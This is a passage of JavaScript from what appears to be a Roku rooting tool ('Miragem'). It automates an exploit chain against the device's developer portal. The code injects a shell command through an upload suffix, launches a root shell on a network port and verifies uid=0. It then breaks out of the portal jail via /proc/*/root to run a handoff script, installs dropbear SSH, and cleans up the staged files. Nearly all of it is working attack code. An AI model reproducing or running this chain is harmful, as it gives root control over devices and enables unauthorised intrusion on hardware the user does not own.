    log(t('r161LogExtract'), 'info');
    await runDclCommand(session, 'busybox mkdir -p /incoming/w', { onLog: log, convertTimeoutMs: 8000, convertRetries: 2 });
    const unzip = await runDclCommand(session, `busybox unzip -o /incoming/devlib_${tag}.zip -d /incoming/w`, { onLog: log, convertTimeoutMs: 12000, convertRetries: 2 });
    if (!/inflating:\s+p\b/i.test(unzip.output) || !/inflating:\s+r\b/i.test(unzip.output)) {
      throw new Error(t('r161ErrExtract', { out: unzip.output.slice(0, 200) || '?' }));
    }
    const cp = await runDclCommand(session, 'busybox cp /incoming/w/p /cgi-bin/pkgs/p', { onLog: log, convertTimeoutMs: 10000, convertRetries: 2 });
    if (/No such file|error|denied/i.test(cp.output || '')) throw new Error(t('r161ErrCopy', { out: cp.output.slice(0, 200) }));
    stage('root');
    log(t('r161LogRootStart'), 'info');
    const cmd = 'busybox sh /incoming/w/r';
    const suffix = buildDclCommandSuffix(cmd);
    await uploadDclArchive(session, buildPlaceholderDclZip(), suffix, { onLog: log, retries: uploadRetries, timeoutMs: 20000 });
    const conv = await convertDclToSquash(session, { timeoutMs: Math.min(rootTimeoutMs, 65000), retries: 1, onLog: log });
    // root_orch3 may still be finishing after HTTP timeout/response; poll output + port.
    const deadline = nowMs() + rootTimeoutMs;
    let out = '';
    let portUp = false;
    while (nowMs() < deadline) {
      if (signal && signal.aborted) throw Object.assign(new Error(t('portalErrCancelled')), { cancelled: true });
      try { out = await fetchDclOut(session, { retries: 1, timeoutMs: 4000, onLog: () => {} }); } catch { /* retry */ }
      try { portUp = !!(await transport.probePort({ host, port: rootPort, timeoutMs: 600 })); } catch { portUp = false; }
      if (portUp && /ROOTSHELL_READY/i.test(out)) break;
      if (portUp && nowMs() + 1500 >= deadline) break;
      if (/ORCH failed|ORCH target not found|ORCH .*patch failed/i.test(out) && !conv.timeout) break;
      await sleep(700);
    }
    result.output = out;
    if (!portUp) throw new Error(t('r161ErrRootTimeout', { out: (out || '').slice(-240) || '?' }));
    stage('verify');
    const idRes = await rootShellExec(transport, host, 'id 2>&1', { port: rootPort, timeoutMs: 8000 });
    result.rootVerified = idRes.ok && /uid=0\(root\)|uid=0\b/.test(idRes.output);
    if (!result.rootVerified) throw new Error(t('r161ErrRootVerify', { out: (idRes.output || '').slice(0, 160) || '?' }));
    result.root = true;
    const kv = await rootShellExec(transport, host, 'uname -r 2>&1; head -n 1 /proc/version 2>&1', { port: rootPort, timeoutMs: 8000 });
    const kvOut = kv.output || '';
    const kernelOk = kvOut.includes(target.kernel) && (!target.kernel_build || kvOut.includes(target.kernel_build));
    result.kernelOutput = kvOut.slice(0, 360);
    result.targetVerified = kernelOk;
    if (!kernelOk) throw Object.assign(new Error(t('r161ErrKernelVerify', { out: result.kernelOutput || '?' })), { root: true });
    result.ok = true;
    stage('root_done');
    log(t('r161LogRootOk', { port: rootPort, kernel: target.kernel }), 'ok');
    return result;
  } catch (e) {
    result.error = e.message || String(e);
    log(t('r161LogError', { err: result.error }), 'error');
    return result;
  }
}

/** Build the manager/SSH bundle from the embedded Miragem app ZIP + this target. */
export function buildRoku161HandoffZip({ appZipBytes, target, handoffScript, extraFiles = {} } = {}) {
  if (!appZipBytes || !appZipBytes.length) throw new Error(t('r161ErrNoAppZip'));
  if (!target) throw new Error(t('r161ErrTargetInvalid', { reason: 'target' }));
  const files = unzipSync(asBytes(appZipBytes));
  const dec = new TextDecoder();
  const fin = (p) => files[p] ? normalizeBytes(files[p]) : null;
  const extra = {};
  const picks = [
    ['bin/miragemd', 'miragemd', 0o755],
    ['bin/miragem-privacy', 'miragem-privacy', 0o755],
    ['bin/mqfd', 'mqfd', 0o755],
    ['bin/ecp', 'ecp', 0o755],
    ['bin/fbserve', 'fbserve', 0o755],
    ['bin/zipapp_apply.sh', 'zipapp_apply.sh', 0o755],
    ['bin/dlna_apply.sh', 'dlna_apply.sh', 0o755],
    ['bin/apps.sh', 'apps.sh', 0o755],
    ['bin/miragem_bootstrap.sh', 'miragem_bootstrap.sh', 0o755],
    ['bin/manager.html', 'manager.html', 0o644],
    ['bin/kernels.json', 'kernels.json', 0o644],
    ['bin/store-index.json', 'store-index.json', 0o644],
    ['bin/ssh_dropbear', 'ssh_dropbear', 0o755],
    ['bin/ssh_dropbearkey', 'ssh_dropbearkey', 0o755],
    ['bin/ssh_sftp-server', 'ssh_sftp-server', 0o755],
    ['bin/ssh_scp', 'ssh_scp', 0o755],
    ['bin/ssh_cryptpw', 'ssh_cryptpw', 0o755],
    ['bin/ssh_start.sh', 'ssh_start.sh', 0o755],
    ['bin/ssh_neofetch.sh', 'ssh_neofetch.sh', 0o755],
    ['bin/ssh_shadow', 'ssh_shadow', 0o600],
  ];
  for (const [src, dst, mode] of picks) {
    const data = fin(src);
    if (data) extra[dst] = { data, mode };
    else if (dst === 'miragemd' || dst === 'manager.html') throw new Error(t('r161ErrBundleFile', { file: src }));
  }
  if (!extra['kernels.json']) extra['kernels.json'] = { data: utf8Encode(JSON.stringify({ schema: 1, updated: '', targets: [target] }, null, 2) + '\n'), mode: 0o644 };
  else {
    // Overwrite the ZIP's bin/kernels.json with the matched target copy (app zip is already current, but keep robust).
  }
  extra['target.env'] = { data: utf8Encode(targetEnvFromTarget(target)), mode: 0o644 };
  extra['target.json'] = { data: utf8Encode(JSON.stringify(target, null, 2) + '\n'), mode: 0o644 };
  if (!handoffScript) throw new Error(t('r161ErrBundleFile', { file: 'handoff.sh' }));
  extra['handoff.sh'] = { data: utf8Encode(String(handoffScript)), mode: 0o755 };
  extra['handoff.marker'] = { data: utf8Encode('miragem-roku161-handoff\n'), mode: 0o644 };
  for (const [k, v] of Object.entries(extraFiles || {})) extra[k] = v;
  return buildDclZip(extra);
}

/** Best-effort manager/SSH handoff via root shell 23230 (uses the embedded app ZIP). */
export async function runRoku161ManagerHandoff(transport, {
  host, portalPort = 80, username = 'rokudev', password = '', target,
  appZipBytes, handoffScript, rootPort = null, tempTags = [],
  onLog = defaultLogger, onStage = () => {}, signal = null, waitManagerMs = 20000, managerPort = 8090, managerProbe = null,
} = {}) {
  const logs = [];
  const log = (msg, level = 'info') => { const e = { t: nowMs(), level, msg }; logs.push(e); try { onLog(msg, level, e); } catch { /* ignore */ } };
  const result = { ok: false, managerOnline: false, sshOpen: false, status: null, tags: [], logs, error: '', output: '' };
  try {
    if (!host) throw new Error(t('portalErrNoHost'));
    const pass = password == null ? '' : String(password);
    if (!pass) throw new Error(t('digestPassRequired'));
    if (!target) throw new Error(t('r161ErrTargetInvalid', { reason: 'target' }));
    const port = Number(rootPort || target.root_chain?.root_port) || ROKU161_ROOT_PORT;
    onStage('bundle');
    log(t('r161LogHandoffBuild'), 'info');
    const zip = buildRoku161HandoffZip({ appZipBytes, target, handoffScript });
    const tag = 'm' + randomDclTag(5);
    result.tags.push(tag);
    const session = new PortalDclSession(transport, { host, portalPort, username, password: pass, onLog: log, signal });
    await session.ensureChallenge();
    await uploadDclArchive(session, zip, tag, { onLog: log, retries: 4, timeoutMs: 45000 });
    log(t('r161LogHandoffExtract', { size: formatBytes(zip.length) }), 'info');
    await runDclCommand(session, 'busybox mkdir -p /incoming/m', { onLog: log, convertTimeoutMs: 8000, convertRetries: 2 });
    const ex = await runDclCommand(session, `busybox unzip -o /incoming/devlib_${tag}.zip -d /incoming/m`, { onLog: log, convertTimeoutMs: 20000, convertRetries: 2 });
    if (!/handoff\.marker/i.test(ex.output) || !/miragemd/i.test(ex.output)) {
      throw new Error(t('r161ErrExtract', { out: ex.output.slice(0, 200) || '?' }));
    }
    onStage('handoff');
    log(t('r161LogHandoffRun'), 'info');
    const cmd = 'for p in /proc/[0-9]*/root/incoming/m; do if [ -f "$p/handoff.marker" ] && [ -f "$p/handoff.sh" ]; then /bin/sh "$p/handoff.sh" "$p"; break; fi; done';
    const hr = await rootShellExec(transport, host, cmd, { port, timeoutMs: 30000 });
    result.output = (hr.output || '').slice(0, 4000);
    if (!hr.ok) log(t('r161LogHandoffShellWarn'), 'warn');
    const deadline = nowMs() + waitManagerMs;
    while (nowMs() < deadline) {
      if (signal && signal.aborted) throw Object.assign(new Error(t('portalErrCancelled')), { cancelled: true });
      try {
        if (typeof managerProbe === 'function') {
          const st = await managerProbe();
          if (st && st.ok) { result.managerOnline = true; result.status = st.data || st; break; }
        } else {
          const open = await transport.probePort({ host, port: managerPort, timeoutMs: 600 });
          if (open) {
            const r = await httpSend(transport, { method: 'GET', url: `http://${host}:${managerPort}/api/status`, timeoutMs: 2500, headers: { Accept: 'application/json' } });
            if (r.status >= 200 && r.status < 300) {
              try { result.status = JSON.parse(responseText(r)); } catch { /* ignore */ }
              result.managerOnline = true; break;
            }
          }
        }
      } catch { /* retry */ }
      await sleep(600);
    }
    try { result.sshOpen = !!(await transport.probePort({ host, port: 22, timeoutMs: 600 })); } catch { result.sshOpen = false; }
    result.ok = result.managerOnline;
    log(result.managerOnline
      ? t('r161LogHandoffOk', { manager: result.status ? `root=${!!result.status.root}` : 'online', ssh: String(result.sshOpen) })
      : t('r161LogHandoffFail'), result.managerOnline ? 'ok' : 'warn');
    return result;
  } catch (e) {
    result.error = e.message || String(e);
    log(t('r161LogError', { err: result.error }), 'error');
    return result;
  }
}

/** Best-effort cleanup of files staged in the portal jail (requires root shell). */
export async function cleanupRoku161Temp(transport, host, { port = ROKU161_ROOT_PORT, tags = [] } = {}) {
  const safeTags = (tags || []).filter((x) => /^[a-z0-9]{2,12}$/i.test(String(x)));
  const pats = safeTags.map((x) => `"$r"/incoming/devlib_${x}.zip`).join(' ');
  const cmd = `for r in /proc/[0-9]*/root; do [ -d "$r/incoming" ] || continue; rm -rf "$r/incoming/w" "$r/incoming/m" "$r/cgi-bin/pkgs/p" "$r"/incoming/devlib_dcl_* ${pats}; done; echo CLEANED`;
  const res = await rootShellExec(transport, host, cmd, { port, timeoutMs: 8000 });
  return { ok: res.ok, output: res.output };
}
